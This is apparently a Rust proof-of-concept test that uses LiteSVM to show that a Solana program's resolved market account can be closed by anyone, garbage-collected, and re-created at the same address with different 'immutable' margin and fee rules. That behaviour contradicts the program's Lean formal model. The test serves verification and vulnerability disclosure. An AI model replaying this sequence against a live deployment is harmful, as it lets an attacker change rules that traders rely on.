// D2 consequence test: certified percolator.so on real Agave (LiteSVM 0.18.2).
// A drained RESOLVED market is closed via Core Op 19 (permissionless); the runtime then garbage-collects
// the 0-lamport account; the keypair holder re-creates the same pubkey as a NEW market with different
// immutable rules. The Lean model keeps a core-owned 'DEAD' tombstone, so it rejects step 4.
use litesvm::LiteSVM;
use solana_account::Account;
use solana_address::Address;
use solana_clock::Clock;
use solana_instruction::{AccountMeta, Instruction};
use solana_message::Message;
use solana_transaction::Transaction;
use std::{env, fs};

fn sys() -> Address { Address::from([0u8; 32]) }
fn rd64(d: &[u8], o: usize) -> u64 { u64::from_le_bytes(d[o..o + 8].try_into().unwrap()) }
fn rd16(d: &[u8], o: usize) -> u16 { u16::from_le_bytes(d[o..o + 2].try_into().unwrap()) }

fn send(svm: &mut LiteSVM, payer: &Address, label: &str, ixs: &[Instruction]) -> Result<(), String> {
    let tx = Transaction::new_unsigned(Message::new(ixs, Some(payer)));
    match svm.send_transaction(tx) {
        Ok(_) => { println!("  [{label}] OK"); Ok(()) }
        Err(e) => { let s = format!("{:?}", e.err); println!("  [{label}] ERR {s}"); Err(s) }
    }
}
fn create_account(from: &Address, new: &Address, lamports: u64, space: u64, owner: &Address) -> Instruction {
    let mut d = vec![0, 0, 0, 0];
    d.extend_from_slice(&lamports.to_le_bytes());
    d.extend_from_slice(&space.to_le_bytes());
    d.extend_from_slice(owner.as_ref());
    Instruction { program_id: sys(), accounts: vec![AccountMeta::new(*from, true), AccountMeta::new(*new, true)], data: d }
}
fn warp(svm: &mut LiteSVM, slot: u64) {
    svm.set_sysvar(&Clock { slot, epoch_start_timestamp: 0, epoch: 0, leader_schedule_epoch: 0, unix_timestamp: 1_700_000_000 + slot as i64 });
}
fn show(svm: &LiteSVM, name: &str, k: &Address, core: &Address) {
    match svm.get_account(k) {
        Some(a) if a.lamports > 0 || !a.data.is_empty() => {
            let own = if a.owner == *core { "core".to_string() } else if a.owner == sys() { "SystemProgram".to_string() } else { format!("{}", a.owner) };
            let magic = if a.data.len() >= 4 { format!("{:02x?}", &a.data[0..4]) } else { "-".into() };
            println!("    {name}: lamports={} owner={own} data_len={} magic={magic}", a.lamports, a.data.len());
        }
        _ => println!("    {name}: (does not exist: lamports=0 data_len=0 owner=SystemProgram)"),
    }
}
fn create_market_ix(core: &Address, dex: &Address, mkt: &Address, mint: &Address, orac: &Address, im: u64, front: u16) -> Instruction {
    let mut ix = vec![0u8; 123];
    ix[0] = 2;
    for (i, v) in [50_000_000u64, im, 500, 50, 10, 50, 100_000_000, 0, 100].iter().enumerate() {
        ix[1 + 8 * i..9 + 8 * i].copy_from_slice(&v.to_le_bytes());
    }
    ix[73..81].copy_from_slice(&1_000_000u64.to_le_bytes());
    ix[81..113].copy_from_slice(&[0x55u8; 32]); // rewardRecipient (required non-zero when tradeFeeBps>0)
    ix[113..121].copy_from_slice(&(((100u64) << 48) | (50u64 << 32)).to_le_bytes());
    ix[121..123].copy_from_slice(&front.to_le_bytes());
    Instruction { program_id: *core, accounts: vec![
        AccountMeta::new(*dex, false), AccountMeta::new(*mkt, false),
        AccountMeta::new_readonly(*mint, false), AccountMeta::new_readonly(*orac, false)], data: ix }
}

fn main() {
    let args: Vec<String> = env::args().collect();
    let elf = fs::read(&args[1]).expect("percolator.so");
    let mut svm = LiteSVM::new().with_sigverify(false).with_blockhash_check(false);
    let core = Address::from([0x11u8; 32]);
    svm.add_program(core, &elf).unwrap();
    let payer = Address::from([0xFEu8; 32]);
    let admin = Address::from([0xA1u8; 32]);
    let creator = Address::from([0xA2u8; 32]);
    for k in [payer, admin, creator] {
        svm.set_account(k, Account { lamports: 100_000_000_000, data: vec![], owner: sys(), executable: false, rent_epoch: 0 }).unwrap();
    }
    // DEX account: magic PDEX, version 2, nextMarketId=1; quote mint key arbitrary (CreateMarket only compares keys)
    let mint = Address::from([0x33u8; 32]);
    let orac = Address::from([0x44u8; 32]);
    let dex = Address::from([0xD0u8; 32]);
    let mut dd = vec![0u8; 136];
    dd[0..4].copy_from_slice(&0x58454450u32.to_le_bytes()); dd[4] = 2;
    dd[8..40].copy_from_slice(mint.as_ref());
    dd[72..80].copy_from_slice(&1u64.to_le_bytes()); dd[80..88].copy_from_slice(&1u64.to_le_bytes());
    svm.set_account(dex, Account { lamports: 2_000_000, data: dd, owner: core, executable: false, rent_epoch: 0 }).unwrap();
    let mkt = Address::from([0xE0u8; 32]); // keypair account owned by `creator`'s key control
    warp(&mut svm, 100);
    send(&mut svm, &payer, "fund+allocate market acct", &[create_account(&creator, &mkt, 5_000_000, 464, &core)]).unwrap();
    println!("== Step 1: CreateMarket(imBps=1000, maxFrontBps=500)");
    send(&mut svm, &payer, "CreateMarket#1", &[create_market_ix(&core, &dex, &mkt, &mint, &orac, 1000, 500)]).unwrap();
    let a = svm.get_account(&mkt).unwrap();
    println!("    market: marketId={} imBps={} maxFrontBps={} status={}", rd64(&a.data, 8), rd64(&a.data, 128), rd16(&a.data, 6), a.data[4]);
    println!("== Step 2: oracle goes stale -> StartWindDown(op14) -> ResolveMarket(op16) (no OI, no legs)");
    warp(&mut svm, 1000);
    send(&mut svm, &payer, "StartWindDown", &[Instruction { program_id: core, accounts: vec![AccountMeta::new(mkt, false)], data: vec![14] }]).unwrap();
    send(&mut svm, &payer, "ResolveMarket", &[Instruction { program_id: core, accounts: vec![AccountMeta::new(dex, false), AccountMeta::new(mkt, false)], data: vec![16] }]).unwrap();
    println!("== Step 3: anyone calls CloseAccount(op19) on the drained RESOLVED market (permissionless)");
    let attacker = Address::from([0xA3u8; 32]);
    svm.set_account(attacker, Account { lamports: 1_000_000_000, data: vec![], owner: sys(), executable: false, rent_epoch: 0 }).unwrap();
    show(&svm, "market BEFORE close", &mkt, &core);
    send(&mut svm, &payer, "CloseAccount", &[Instruction { program_id: core, accounts: vec![
        AccountMeta::new(mkt, false), AccountMeta::new(attacker, true), AccountMeta::new(attacker, false)], data: vec![19] }]).unwrap();
    show(&svm, "market AFTER close (Agave)", &mkt, &core);
    println!("    (Lean World.commitTx would keep: owner=core, data_len=464, magic=DEAD)");
    println!("== Step 4: keypair holder re-creates the SAME pubkey as a new market with different 'immutable' rules");
    send(&mut svm, &payer, "re-allocate market acct", &[create_account(&creator, &mkt, 5_000_000, 464, &core)]).unwrap();
    let r = send(&mut svm, &payer, "CreateMarket#2", &[create_market_ix(&core, &dex, &mkt, &mint, &orac, 2000, 5000)]);
    let a = svm.get_account(&mkt).unwrap();
    println!("    market: marketId={} imBps={} maxFrontBps={} status={}", rd64(&a.data, 8), rd64(&a.data, 128), rd16(&a.data, 6), a.data[4]);
    println!("    => same pubkey, frozen fields changed (AuthFrozen would require equal mktFrozenFields or a retired account): {}", if r.is_ok() { "REACHABLE ON AGAVE" } else { "blocked" });
}
